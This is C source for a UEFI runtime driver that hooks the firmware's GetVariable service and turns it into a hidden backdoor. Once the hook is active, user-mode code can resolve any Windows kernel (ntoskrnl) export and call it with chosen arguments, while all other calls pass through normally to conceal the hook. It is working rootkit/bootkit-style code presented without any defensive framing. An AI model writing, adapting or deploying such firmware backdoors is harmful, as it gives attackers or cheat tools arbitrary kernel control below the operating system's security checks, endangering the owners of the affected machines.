#include <Uefi.h>
#include <Library/UefiBootServicesTableLib.h>
#include <Library/UefiRuntimeServicesTableLib.h>
#include <Library/UefiDriverEntryPoint.h>
#include <Library/BaseLib.h>
#include <Library/BaseMemoryLib.h>
#include <Guid/EventGroup.h>
#include "hooks.h"

#define CMD_MAGIC   0x12345678
#define MAX_ARGS    8

typedef UINT64 (EFIAPI *GENERIC_FN)();

//
// Shared struct — lives in usermode page-aligned allocation
//
//   FunctionName : null-terminated CHAR16, name to resolve from ntoskrnl
//   ArgCount     : number of parameters (0..8)
//   Args[0..7]   : parameters passed to the function
//   ReturnValue  : result written back by driver
//   Status       : 0 = pending, 1 = success, 2 = resolve failed
//
typedef struct {
    UINT32   Magic;
    CHAR16   FunctionName[64];
    UINT32   ArgCount;
    UINT64   Args[MAX_ARGS];
    UINT64   ReturnValue;
    UINT32   Status;
} CALL_COMMAND;

typedef VOID * (EFIAPI *MM_GET_SYSTEM_ROUTINE_ADDRESS)(IN VOID *Name);

static EFI_GET_VARIABLE            gOrigGetVariable;
static VOID                       *gHookFn;
static UINT8                       gBackup[12];
static EFI_EVENT                   gVamEvent;
static MM_GET_SYSTEM_ROUTINE_ADDRESS gMmGetSystemRoutineAddress;

static UINT64
DispatchCall (GENERIC_FN Fn, UINT32 Count, UINT64 *A)
{
    switch (Count) {
    case 0:  return Fn();
    case 1:  return Fn(A[0]);
    case 2:  return Fn(A[0],A[1]);
    case 3:  return Fn(A[0],A[1],A[2]);
    case 4:  return Fn(A[0],A[1],A[2],A[3]);
    case 5:  return Fn(A[0],A[1],A[2],A[3],A[4]);
    case 6:  return Fn(A[0],A[1],A[2],A[3],A[4],A[5]);
    case 7:  return Fn(A[0],A[1],A[2],A[3],A[4],A[5],A[6]);
    case 8:  return Fn(A[0],A[1],A[2],A[3],A[4],A[5],A[6],A[7]);
    default: return 0;
    }
}

static EFI_STATUS EFIAPI
HookedGetVariable (
    IN     CHAR16    *VariableName,
    IN     EFI_GUID  *VendorGuid,
    OUT    UINT32    *Attributes    OPTIONAL,
    IN OUT UINTN     *DataSize,
    OUT    VOID      *Data          OPTIONAL
    )
{
    if (VariableName != NULL && Data != NULL &&
        *DataSize >= sizeof(CALL_COMMAND))
    {
        CALL_COMMAND *Cmd = (CALL_COMMAND *)Data;

        if (Cmd->Magic == CMD_MAGIC && Cmd->Status == 0)
        {
            // First call: client must send MmGetSystemRoutineAddress
            if (gMmGetSystemRoutineAddress == NULL)
            {
                // ArgCount == 0 and FunctionName == "init" means
                // Args[0] holds MmGetSystemRoutineAddress pointer
                if (Cmd->ArgCount == 0 && Cmd->FunctionName[0] == L'!')
                {
                    gMmGetSystemRoutineAddress =
                        (MM_GET_SYSTEM_ROUTINE_ADDRESS)Cmd->Args[0];
                    Cmd->Status = 1;
                    return EFI_SUCCESS;
                }
                Cmd->Status = 2;
                return EFI_SUCCESS;
            }

            // Resolve the function
            VOID *Addr = gMmGetSystemRoutineAddress(Cmd->FunctionName);
            if (Addr == NULL)
            {
                Cmd->Status = 2;  // resolve failed
                return EFI_SUCCESS;
            }

            // Call it
            if (Cmd->ArgCount > MAX_ARGS)
                Cmd->ArgCount = MAX_ARGS;

            Cmd->ReturnValue = DispatchCall(
                                   (GENERIC_FN)Addr,
                                   Cmd->ArgCount,
                                   Cmd->Args);
            Cmd->Status = 1;  // success
            return EFI_SUCCESS;
        }
    }

    remove_hook ((VOID *)gOrigGetVariable, gBackup);
    EFI_STATUS Status = gOrigGetVariable (VariableName, VendorGuid, Attributes, DataSize, Data);
    hook_jmp64_indirect ((VOID *)gOrigGetVariable, gHookFn, gBackup);
    return Status;
}

static VOID EFIAPI
VirtualAddressMapChangeEvent (
    IN EFI_EVENT  Event,
    IN VOID       *Context
    )
{
    remove_hook ((VOID *)gOrigGetVariable, gBackup);

    gRT->ConvertPointer (0, (VOID **)&gOrigGetVariable);
    gRT->ConvertPointer (0, &gHookFn);

    hook_jmp64_indirect ((VOID *)gOrigGetVariable, gHookFn, gBackup);
}

EFI_STATUS EFIAPI
RuntimeDriverEntry (
    IN EFI_HANDLE        ImageHandle,
    IN EFI_SYSTEM_TABLE  *SystemTable
    )
{
    gOrigGetVariable = gRT->GetVariable;
    gHookFn          = (VOID *)HookedGetVariable;

    hook_jmp64_indirect ((VOID *)gOrigGetVariable, gHookFn, gBackup);

    gBS->CreateEventEx (
        EVT_NOTIFY_SIGNAL,
        TPL_NOTIFY,
        VirtualAddressMapChangeEvent,
        NULL,
        &gEfiEventVirtualAddressChangeGuid,
        &gVamEvent);

    return EFI_SUCCESS;
}
